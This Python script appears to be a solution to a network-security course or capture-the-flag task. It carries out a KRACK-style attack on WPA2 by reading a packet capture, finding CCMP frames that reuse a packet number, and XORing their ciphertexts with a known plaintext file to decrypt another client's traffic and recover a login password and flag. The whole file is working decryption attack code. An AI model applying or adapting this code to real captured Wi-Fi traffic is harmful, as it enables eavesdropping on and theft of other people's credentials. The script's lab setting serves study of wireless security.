"""
Task 2 - Key Reinstallation Attack (KRACK)
Recovers a WPA2-Personal client's login password by exploiting AES-CCMP
nonce (PN) reuse with a known plaintext file.
"""

import re
from collections import defaultdict
from scapy.all import Dot11, Dot11CCMP, EAPOL, rdpcap

PCAP_FILE = "capture-7.pcap"
KNOWN_PLAINTEXT_FILE = "expense-form.txt"

# Encrypted CCMP frame body layout:
# LLC/SNAP (8 B) + IPv4 (20 B) + TCP (20 B) + TCP payload + MIC (8 B)
LLC_SNAP_LEN = 8
TCP_PAYLOAD_OFFSET = 48
MIC_LEN = 8
MIN_DATA_BODY_LEN = TCP_PAYLOAD_OFFSET + MIC_LEN

DOT11_RETRY_FLAG = 0x08


def xor_bytes(a: bytes, b: bytes) -> bytes:
    """Return the byte-wise XOR of two byte sequences up to the shorter length."""
    return bytes(x ^ y for x, y in zip(a, b))


def is_printable_ascii(data: bytes) -> bool:
    """Check whether every byte in data is printable ASCII or whitespace (CR/LF/TAB)."""
    return bool(data) and all(32 <= b <= 126 or b in (9, 10, 13) for b in data)


def extract_pn(ccmp: Dot11CCMP) -> int:
    """Reconstruct the 48-bit CCMP Packet Number (PN) from the 6 header bytes."""
    return (
        (ccmp.PN5 << 40)
        | (ccmp.PN4 << 32)
        | (ccmp.PN3 << 24)
        | (ccmp.PN2 << 16)
        | (ccmp.PN1 << 8)
        | ccmp.PN0
    )


def print_eapol_frames(pkts) -> None:
    """List EAPOL frames to identify the 4-way handshake and Message 3 replay."""
    print("=== EAPOL Frames (4-Way Handshake / Message 3 Replay) ===")
    for idx, pkt in enumerate(pkts, start=1):
        if pkt.haslayer(EAPOL):
            ta = pkt[Dot11].addr2 if pkt.haslayer(Dot11) else "?"
            ra = pkt[Dot11].addr1 if pkt.haslayer(Dot11) else "?"
            print(f"Frame #{idx:<3}: {ta} -> {ra} (len={len(pkt)} B)")


def find_reused_pn_pairs(pkts) -> list[tuple]:
    """
    Group non-retry CCMP frames by (Transmitter Address, PN) and return pairs
    sharing the same keystream (confirmed by an all-zero LLC/SNAP XOR).
    """
    by_ta_pn = defaultdict(list)

    for idx, pkt in enumerate(pkts, start=1):
        if not (pkt.haslayer(Dot11) and pkt.haslayer(Dot11CCMP)):
            continue

        dot11 = pkt[Dot11]
        # Skip standard Wi-Fi retransmissions, which repeat the exact same frame
        if dot11.FCfield & DOT11_RETRY_FLAG:
            continue

        ra = dot11.addr1
        ta = dot11.addr2
        ccmp = pkt[Dot11CCMP]
        pn = extract_pn(ccmp)
        body = bytes(ccmp.data)

        by_ta_pn[(ta, pn)].append((idx, ra, body))

    valid_pairs = []
    print("\n=== Candidate Frame Pairs Sharing (TA, PN) ===")
    for (ta, pn), frames in sorted(by_ta_pn.items(), key=lambda x: x[0][1]):
        if len(frames) < 2:
            continue

        for a in range(len(frames)):
            for b in range(a + 1, len(frames)):
                i1, ra1, c1 = frames[a]
                i2, ra2, c2 = frames[b]

                # Ignore identical frames or frames too short to carry a TCP payload
                if c1 == c2 or len(c1) <= MIN_DATA_BODY_LEN or len(c2) <= MIN_DATA_BODY_LEN:
                    continue

                # Both IPv4 frames start with the same 8-byte LLC/SNAP header,
                # so XORing them yields 0x00*8 iff the exact same keystream was reused
                same_keystream = xor_bytes(c1[:LLC_SNAP_LEN], c2[:LLC_SNAP_LEN]) == b"\x00" * LLC_SNAP_LEN

                print(
                    f"TA={ta} | PN={pn:<3} | "
                    f"Frame #{i1} (RA={ra1}, ccmp_body={len(c1)} B) vs "
                    f"#{i2} (RA={ra2}, ccmp_body={len(c2)} B) | "
                    f"LLC_XOR_ZERO={same_keystream}"
                )

                if same_keystream:
                    valid_pairs.append((ta, pn, i1, c1, i2, c2))

    return valid_pairs


def decrypt_pair(c1: bytes, c2: bytes, known_plain: bytes) -> bytes | None:
    """
    Compute P2 = (C1 XOR C2) XOR P1 on the TCP payload (after stripping the 8-byte MIC).
    Checks direct alignment at byte offset 48 first, then falls back to sliding offsets.
    """
    xored = xor_bytes(c1[:-MIC_LEN], c2[:-MIC_LEN])
    payload_xor = xored[TCP_PAYLOAD_OFFSET:]

    # 1. Direct alignment: known plaintext starts right at the TCP payload (offset 48)
    dec = xor_bytes(payload_xor, known_plain)
    if len(dec) >= 32 and is_printable_ascii(dec):
        return dec

    # 2. Fallback: known plaintext shifted inside the file (multi-segment upload)
    for file_off in range(1, max(1, len(known_plain) - 32)):
        dec = xor_bytes(payload_xor, known_plain[file_off:])
        if b"netsec{" in dec or (len(dec) >= 32 and is_printable_ascii(dec)):
            return dec

    # 3. Fallback: known plaintext starts after an HTTP header inside the TCP payload
    for pkt_off in range(TCP_PAYLOAD_OFFSET + 1, max(TCP_PAYLOAD_OFFSET + 1, len(xored) - 32)):
        dec = xor_bytes(xored[pkt_off:], known_plain)
        if b"netsec{" in dec or (len(dec) >= 32 and is_printable_ascii(dec)):
            return dec

    return None


def main() -> None:
    pkts = rdpcap(PCAP_FILE)
    with open(KNOWN_PLAINTEXT_FILE, "rb") as f:
        known_plain = f.read()

    print_eapol_frames(pkts)
    valid_pairs = find_reused_pn_pairs(pkts)

    print("\n=== Known-Plaintext Decryption ===")
    for ta, pn, i1, c1, i2, c2 in valid_pairs:
        decrypted = decrypt_pair(c1, c2, known_plain)
        if decrypted is None:
            continue

        text = decrypted.decode("utf-8", errors="replace")
        print(f"Match on TA={ta}, PN={pn} (Frame #{i1} XOR Frame #{i2}):\n")
        print(text)

        flag_match = re.search(r"netsec\{[^}]+\}", text)
        if flag_match:
            print(f"\nRecovered flag: {flag_match.group(0)}")


if __name__ == "__main__":
    main()
